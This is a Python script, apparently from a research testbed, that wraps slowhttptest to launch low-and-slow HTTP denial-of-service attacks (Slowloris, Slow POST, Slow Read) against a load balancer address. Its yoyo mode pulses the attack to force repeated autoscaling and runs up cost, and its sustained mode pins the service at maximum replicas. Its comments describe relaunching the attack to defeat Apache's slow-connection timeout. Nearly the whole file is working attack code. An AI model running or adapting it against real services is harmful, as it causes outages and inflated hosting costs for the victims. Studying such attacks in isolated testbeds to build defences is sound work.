#!/usr/bin/env python3
# Copyright (C) 2022 Alexandre Mitsuru Kaihara
#
#    This program is free software: you can redistribute it and/or modify
#    it under the terms of the GNU General Public License as published by
#    the Free Software Foundation, either version 3 of the License, or
#    (at your option) any later version.
#
#    This program is distributed in the hope that it will be useful,
#    but WITHOUT ANY WARRANTY; without even the implied warranty of
#    MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
#    GNU General Public License for more details.
#
#    You should have received a copy of the GNU General Public License
#    along with this program.  If not, see <http://www.gnu.org/licenses/>.

# Brief: EDoS attacker wrapper. Runs INSIDE an attacker container. It ensures
# slowhttptest is installed, then drives a low-and-slow attack (Slowloris /
# Slow POST / Slow Read) against the load balancer VIP. Two orchestration modes:
#   sustained -> keep the tool running: pins the service at max replicas.
#   yoyo      -> pulse ON for PULSE_ON then OFF for PULSE_OFF: forces repeated
#                scale-up/scale-down cycles (the classic EDoS pattern).
#
# Usage:
#   edos_attacker.py --mode yoyo --target 192.168.100.10 --port 80 \
#       --test slowloris --conns 200 --rate 50 --interval 10 \
#       --pulse-on 20 --pulse-off 20
#
# Instrumentation (audit C6/M5): every phase change and every slowhttptest
# launch/exit is written with real timestamps to /home/attack_events.csv
# (epoch,iso,attacker,event,detail), so the analysis uses the phases that
# actually happened instead of reconstructing them from PULSE_ON/PULSE_OFF.
# Logging only: the attack timing and strength are unchanged.

import argparse
import csv
import datetime
import os
import re
import signal
import socket
import subprocess
import sys
import time

# slowhttptest attack-type flag per test name
TEST_FLAG = {
    'slowloris': '-H',   # slow headers
    'slowpost': '-B',    # slow message body
    'slowread': '-X',    # slow read
}


def ensure_installed():
    if subprocess.run("which slowhttptest", shell=True,
                      capture_output=True).returncode == 0:
        return
    sys.stderr.write(f"[attacker] {_iso(time.time())} installing slowhttptest...\n")
    sys.stderr.flush()
    # The base image ships a dead third-party APT source (bintray/seafile) that
    # makes `apt-get update` exit non-zero. Drop it, and DON'T gate the install
    # on update's exit code (';' not '&&'), otherwise the install never runs.
    subprocess.run(
        "rm -f /etc/apt/sources.list.d/seafile.list; "
        "apt-get update -y; "
        "apt-get install -y slowhttptest",
        shell=True, capture_output=True)
    if subprocess.run("which slowhttptest", shell=True,
                      capture_output=True).returncode != 0:
        sys.stderr.write(f"[attacker] {_iso(time.time())} WARNING: "
                         "slowhttptest install failed\n")
        sys.stderr.flush()


def build_cmd(args, duration):
    flag = TEST_FLAG.get(args.test, '-H')
    url = f"http://{args.target}:{args.port}/"
    # -g/-o would emit a report; we suppress output and just hold connections.
    cmd = (
        f"slowhttptest {flag} -c {args.conns} -r {args.rate} "
        f"-l {duration} -t GET -u {url} -p 3"
    )
    if args.test == 'slowread':
        # Slow READ needs read-window shaping, otherwise it finishes reading the
        # response quickly and the connections close (so nothing stays saturated).
        # -n interval between reads, -w/-y advertised window range, -z bytes/read.
        cmd += (f" -n {args.read_interval} -w {args.read_win_lo} "
                f"-y {args.read_win_hi} -z {args.read_bytes}")
    else:
        # Slow headers/body: -i keeps the request alive, -x bounds follow-up data.
        cmd += f" -i {args.interval} -x 24"
    return cmd


# slowhttptest's own stdout/stderr go here (previously discarded to DEVNULL,
# which left us blind to WHY the tool ended early). Read it to diagnose runs.
SLOWHTTPTEST_LOG = '/home/slowhttptest.log'

# Structured event log, one row per event. event is one of
# start | pulse_on | pulse_off | launch | exit | stop. epoch is the reference
# time (seconds since 1970 UTC, independent of the container timezone); iso is
# the same instant in the container's local time, for people.
EVENTS_CSV = '/home/attack_events.csv'
EVENTS_HEADER = ['epoch', 'iso', 'attacker', 'event', 'detail']
ATTACKER_NAME = socket.gethostname()


def _iso(epoch):
    return datetime.datetime.fromtimestamp(epoch).astimezone().isoformat(
        timespec='milliseconds')


def log_event(event, detail='', say=None):
    # Append one row to EVENTS_CSV and a timestamped line to stderr
    # (attacker.log; `say` replaces the default "event detail" text there).
    # Never raises: logging must not stop the attack.
    now = time.time()
    try:
        new = (not os.path.exists(EVENTS_CSV)
               or os.path.getsize(EVENTS_CSV) == 0)
        with open(EVENTS_CSV, 'a', newline='') as f:
            w = csv.writer(f)
            if new:
                w.writerow(EVENTS_HEADER)
            w.writerow([f"{now:.3f}", _iso(now), ATTACKER_NAME, event, detail])
    except OSError:
        pass
    text = say if say is not None else f"{event} {detail}".rstrip()
    sys.stderr.write(f"[attacker] {_iso(now)} {text}\n")
    sys.stderr.flush()


_STAT_RE = {k: re.compile(k + r':\s*(\d+)')
            for k in ('connected', 'closed', 'error')}
_ANSI_RE = re.compile(r'\x1b\[[0-9;]*[A-Za-z]')


def _slowhttptest_stats(offset):
    # Best effort: slowhttptest prints periodic status blocks
    # ("connected: N", "closed: N", "error: N") into SLOWHTTPTEST_LOG. Read
    # what this run appended and return the peak and the last values.
    try:
        with open(SLOWHTTPTEST_LOG, 'r', errors='replace') as f:
            f.seek(offset)
            text = _ANSI_RE.sub('', f.read())
    except OSError:
        return ''
    out = []
    for key, rx in _STAT_RE.items():
        vals = [int(v) for v in rx.findall(text)]
        if vals:
            if key == 'connected':
                out.append(f"max_connected={max(vals)}")
            out.append(f"last_{key}={vals[-1]}")
    return ' '.join(out)


def run_once(cmd, duration, conns=None):
    # Returns True if slowhttptest exited on its own before the deadline, False
    # if we stopped it because the deadline was reached. The caller uses this to
    # decide whether to relaunch (sustained mode).
    with open(SLOWHTTPTEST_LOG, 'a') as log:
        log.write(f"\n[attacker] {_iso(time.time())} === run: {cmd} "
                  f"(deadline {duration}s) ===\n")
        log.flush()
        offset = log.tell()
        proc = subprocess.Popen(cmd, shell=True, stdout=log, stderr=log)
        log_event('launch', f"pid={proc.pid} conns={conns} deadline_s={duration}")
        deadline = time.time() + duration
        while time.time() < deadline and proc.poll() is None:
            time.sleep(0.5)
        exited_early = proc.poll() is not None
        if not exited_early:
            proc.terminate()
            try:
                proc.wait(timeout=5)
            except subprocess.TimeoutExpired:
                proc.kill()
        else:
            log.write(f"[attacker] {_iso(time.time())} slowhttptest exited early "
                      f"(rc={proc.returncode})\n")
            log.flush()
    reason = 'early' if exited_early else 'deadline'
    stats = _slowhttptest_stats(offset)
    log_event('exit', f"pid={proc.pid} rc={proc.returncode} reason={reason} "
                      f"conns={conns} {stats}".rstrip())
    return exited_early


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument('--mode', default='yoyo', choices=['yoyo', 'sustained'])
    parser.add_argument('--target', required=True)
    parser.add_argument('--port', type=int, default=80)
    parser.add_argument('--test', default='slowloris', choices=list(TEST_FLAG))
    parser.add_argument('--conns', type=int, default=200)
    parser.add_argument('--rate', type=int, default=50)
    parser.add_argument('--interval', type=int, default=10)
    parser.add_argument('--pulse-on', type=int, default=20)
    parser.add_argument('--pulse-off', type=int, default=20)
    # Total run length for sustained mode (0 = unlimited -> a long -l value).
    parser.add_argument('--duration', type=int, default=0)
    # Slow Read (-X) shaping; ignored by the other tests.
    parser.add_argument('--read-interval', type=int, default=5)
    parser.add_argument('--read-win-lo', type=int, default=512)
    parser.add_argument('--read-win-hi', type=int, default=1024)
    parser.add_argument('--read-bytes', type=int, default=32)
    # Name written in attack_events.csv (default: the container hostname).
    parser.add_argument('--name', default=None)
    args = parser.parse_args()

    global ATTACKER_NAME
    if args.name:
        ATTACKER_NAME = args.name

    # Clean shutdown when the orchestrator kills us.
    def _on_sigterm(*_):
        log_event('stop', 'reason=sigterm')
        sys.exit(0)
    signal.signal(signal.SIGTERM, _on_sigterm)

    t_install = time.time()
    ensure_installed()
    log_event('start',
              f"mode={args.mode} test={args.test} conns={args.conns} "
              f"rate={args.rate} pulse_on={args.pulse_on} "
              f"pulse_off={args.pulse_off} duration={args.duration} "
              f"install_s={time.time() - t_install:.1f}")

    if args.mode == 'sustained':
        # Keep the pool saturated for the whole experiment. Ideally a single long
        # run holds the connections the entire time, but slowhttptest can end
        # early (e.g. the backend severs the slow connections), and a single run
        # then leaves the rest of the experiment with zero attack. So relaunch
        # until the total duration is spent -- but ONLY when the tool actually
        # exits, never on a fixed short interval (the old busy-respawn re-ramped
        # from zero every few seconds, which made the pressure bursty).
        total = args.duration if args.duration > 0 else 86400
        deadline = time.time() + total
        attempt = 0
        # Sustained mode is one long ON phase; recorded as such so the analysis
        # treats both modes the same way.
        log_event('pulse_on', 'sustained', say='pulse ON (sustained)')
        while time.time() < deadline:
            remaining = int(deadline - time.time())
            if remaining <= 0:
                break
            attempt += 1
            sys.stderr.write(f"[attacker] {_iso(time.time())} sustained run "
                             f"#{attempt} ({remaining}s left)\n")
            sys.stderr.flush()
            exited_early = run_once(build_cmd(args, duration=remaining),
                                    duration=remaining, conns=args.conns)
            if not exited_early:
                # Held the connections until the deadline: we're done.
                break
            # Exited early: back off briefly so a target that refuses instantly
            # can't spin us in a tight loop, then relaunch for the time left.
            time.sleep(1)
        log_event('pulse_off', 'sustained', say='pulse OFF (sustained)')
        log_event('stop', 'reason=duration_elapsed')
    else:  # yoyo
        cycle = 0
        while True:
            cycle += 1
            log_event('pulse_on', f"cycle={cycle}", say='pulse ON')
            # Hold the pulse for the WHOLE pulse_on. The backend (Apache
            # mod_reqtimeout) severs slow connections after ~20s and slowhttptest
            # then exits; without relaunching, a "60s" pulse lasted only ~20s.
            on_deadline = time.time() + args.pulse_on
            while True:
                remaining = int(on_deadline - time.time())
                if remaining <= 0:
                    break
                if not run_once(build_cmd(args, duration=remaining),
                                duration=remaining, conns=args.conns):
                    break          # held the connections until the deadline
                time.sleep(1)      # exited early: relaunch for the time left
            log_event('pulse_off', f"cycle={cycle}", say='pulse OFF')
            time.sleep(args.pulse_off)


if __name__ == '__main__':
    main()
